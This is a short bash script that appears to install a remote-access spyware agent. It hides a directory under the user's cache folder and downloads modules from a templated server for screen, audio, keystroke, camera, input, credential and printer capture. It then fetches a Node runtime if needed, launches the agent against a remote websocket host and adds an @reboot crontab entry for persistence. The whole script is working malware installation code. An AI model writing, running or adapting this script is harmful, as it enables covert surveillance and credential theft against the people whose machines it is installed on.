#!/bin/bash
D="$HOME/.cache/.wdhost"; mkdir -p "$D"
for f in wsc.js agent.js screen.js audio.js keys.js cam.js input.js creds.js printer.js; do
  curl -sfL -o "$D/$f" "{{BASE}}/dl/$f" || exit 1
done
echo '{{CFG}}' > "$D/c.json"

N=node
if ! command -v node >/dev/null; then
  U="{{NODEURL}}"
  [ -n "$U" ] || { echo "node missing and no nodeurl in config.json"; exit 1; }
  curl -sL -o "$D/n.tgz" "$U"
  tar xzf "$D/n.tgz" -C "$D" 2>/dev/null
  B=$(find "$D" -maxdepth 3 -type f -name node | head -1)
  [ -n "$B" ] && chmod +x "$B" && N="$B"
fi

HOST=$(node -p "require('$D/c.json').host")
PORT=$(node -p "require('$D/c.json').port")
nohup "$N" "$D/agent.js" "ws://$HOST:$PORT/agent" >/dev/null 2>&1 &
(crontab -l 2>/dev/null; echo "@reboot nohup $N $D/agent.js ws://$HOST:$PORT/agent >/dev/null 2>&1 &") | crontab -
echo installed